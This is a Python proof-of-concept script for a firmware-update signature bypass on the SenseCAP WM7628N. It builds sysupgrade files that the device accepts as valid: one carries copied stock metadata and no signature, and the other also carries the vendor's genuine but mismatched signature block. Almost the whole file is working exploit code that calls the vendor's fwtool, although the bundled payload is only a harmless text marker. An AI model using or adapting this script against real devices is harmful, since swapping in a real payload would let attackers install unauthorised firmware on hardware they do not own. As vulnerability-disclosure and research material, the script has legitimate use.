#!/usr/bin/env python3
"""PoC for the SenseCAP WM7628N firmware-update signature bypass (firmware B06-27, v1.0.0).

Builds sysupgrade files that the device-side `validate_firmware_image` / `sysupgrade` report as
valid although the vendor never signed them. The payload is a harmless text marker - it is NOT
working firmware.

  --mode nosig      marker payload + the stock image's fwtool metadata block (the board is listed
                    in "supported_devices"); no signature at all
  --mode vendorsig  the same, plus the stock image's genuine signature block. That signature was
                    made over the stock image, so it is invalid for this payload.

The trailer is appended with OpenWrt's own `fwtool` (-I metadata / -S signature), the tool the
vendor build uses; by default the firmware's own fwtool binary is run with qemu-mipsel:

    build_forged_image.py --vendor-image stock.bin --rootfs <unpacked rootfs> --outdir poc_out

Nothing is modified except the files written into --outdir.
"""
import argparse
import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile

MARKER = b"ATTACKER-CONTROLLED PAYLOAD - NOT A REAL FIRMWARE IMAGE (B06-27 PoC)\n"
PAYLOAD_SIZE = 4096


def payload() -> bytes:
    return MARKER + b"A" * (PAYLOAD_SIZE - len(MARKER))


def fwtool_cmd(a) -> list:
    if a.fwtool:
        return a.fwtool.split()
    if a.rootfs:
        rootfs = os.path.abspath(a.rootfs)
        for q in ("qemu-mipsel", shutil.which("qemu-mipsel-el") or "qemu-mipsel-el"):
            if shutil.which(q):
                return [q, "-L", rootfs, os.path.join(rootfs, "usr/bin/fwtool")]
        sys.exit("qemu-mipsel not found; use --fwtool <command>")
    sys.exit("give --rootfs <unpacked rootfs> or --fwtool <command>")


def run_fwtool(cmd, *args):
    r = subprocess.run(cmd + list(args), capture_output=True, text=True)
    return r.returncode, (r.stdout + r.stderr).strip()


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--vendor-image", required=True, help="stock sysupgrade .bin (read-only)")
    ap.add_argument("--outdir", required=True)
    ap.add_argument("--mode", choices=("nosig", "vendorsig", "both"), default="both")
    ap.add_argument("--rootfs", help="unpacked squashfs root (to run its own fwtool via qemu-mipsel)")
    ap.add_argument("--fwtool", help="explicit fwtool command (OpenWrt host build)")
    a = ap.parse_args()
    cmd = fwtool_cmd(a)
    os.makedirs(a.outdir, exist_ok=True)
    info = {"fwtool": " ".join(cmd), "vendor_image_sha256": hashlib.sha256(open(a.vendor_image, "rb").read()).hexdigest()}
    tmp = tempfile.mkdtemp(prefix="fwtool_")
    try:
        meta, sig = os.path.join(tmp, "meta.json"), os.path.join(tmp, "vendor.ucert")
        rc, out = run_fwtool(cmd, "-q", "-i", meta, a.vendor_image)
        info["stock_metadata_extract_rc"] = rc
        if rc != 0:
            sys.exit("fwtool -i failed on the vendor image: %s" % out)
        info["stock_metadata"] = json.loads(open(meta, "rb").read().rstrip(b"\n"))
        rc, out = run_fwtool(cmd, "-q", "-s", sig, a.vendor_image)
        info["stock_signature_extract_rc"] = rc
        info["stock_signature_bytes"] = os.path.getsize(sig) if rc == 0 else 0
        modes = ("nosig", "vendorsig") if a.mode == "both" else (a.mode,)
        for mode in modes:
            out_bin = os.path.join(a.outdir, "forged_%s.bin" % mode)
            open(out_bin, "wb").write(payload())
            rc, out = run_fwtool(cmd, "-q", "-I", meta, out_bin)
            if rc != 0:
                sys.exit("fwtool -I failed: %s" % out)
            if mode == "vendorsig":
                rc, out = run_fwtool(cmd, "-q", "-S", sig, out_bin)
                if rc != 0:
                    sys.exit("fwtool -S failed: %s" % out)
            data = open(out_bin, "rb").read()
            info[mode] = {"file": out_bin, "size": len(data), "sha256": hashlib.sha256(data).hexdigest()}
    finally:
        shutil.rmtree(tmp, ignore_errors=True)
    for mode in ("nosig", "vendorsig"):
        if mode in info:
            print("%-9s %s  size=%d  sha256=%s" % (mode, os.path.basename(info[mode]["file"]), info[mode]["size"], info[mode]["sha256"]))
    open(os.path.join(a.outdir, "forged_images.json"), "w").write(json.dumps(info, indent=1) + "\n")


if __name__ == "__main__":
    main()
